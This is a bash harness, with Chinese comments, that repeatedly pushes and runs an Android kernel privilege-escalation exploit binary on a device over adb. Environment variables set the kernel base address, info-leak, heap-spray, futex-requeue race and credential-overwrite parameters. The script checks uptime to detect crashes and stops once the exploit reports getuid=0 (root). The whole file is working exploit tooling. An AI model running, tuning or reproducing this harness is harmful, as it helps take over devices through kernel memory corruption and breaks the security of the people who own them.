#!/bin/bash
# MCAST 全假树 + 绝对 timeout + requeue=1（X.prio>waiter）
ADB="adb -s 192.168.31.142:5555"; BIN=${BIN:-/tmp/glf.n9}
ENVS="G12_TEXT_BASE=0xffffff8008080000 G12_LEAK_X8=1 G12_LEAK_VERIFY=1 G12_T1_BF=1 G12_W_TIMEOUT_MS=2000 G12_W_TIMEOUT_ABS=1 G12_RQ_DELAY_MS=50 G12_CLEAN1=1 G12_STAMP_FX1=1 G12_FX1_CREDREL=0x4 G12_FX1_L0=1 G12_FX1_VERIFY=1 G12_FX1_LK_OFF=0xc0 G12_SPRAY_LOOP=3 G12_TRIG_N=1 G12_PARK_SPIN=1 G12_TASK_FROM_CUR=1 G12_R1ONLY=1 G12_R1_PC=0xdead0000000000cc G12_R1_RIGHT=0 G12_SKIP_TRIGGER=1 G12_SKIP_SLIDE=1 G12_MARK_SD=1 G12_FX4_VERIFY=1"
wait_up(){ for i in $(seq 1 110); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && { echo "$U"; return 0; }; sleep 7; done; return 1; }
for a in $(seq 1 ${N:-4}); do
  U0=$(wait_up) || { echo "[$a] no device"; break; }
  timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt' >/dev/null 2>&1
  timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
  echo "[$a] md5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')"
  timeout 240 $ADB shell "cd /data/local/tmp && $ENVS timeout 150 ./glfZ root" 2>&1 | grep -aE "^\[x8\]|clean1|c1-" | head -3
  U1=$(timeout 6 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  M=$(timeout 15 $ADB shell 'cat /sdcard/gl_marks.txt 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
  R=$(echo "$M"|grep -o "rq1=[-0-9]*"|head -1); G=$(echo "$M"|grep -o "fx4 getuid=[0-9]*"|head -1)
  V="CRASH"; [ -n "$U1" ] && [ "$U1" -gt "$U0" ] 2>/dev/null && V="ALIVE"
  echo "[$a] $V ${R:-no-rq1} ${G:-no-getuid} tail=${M: -70}"
  case "$G" in "fx4 getuid=0") echo "[$a] *** CRITERION B ***"; break;; esac
  sleep 10
done
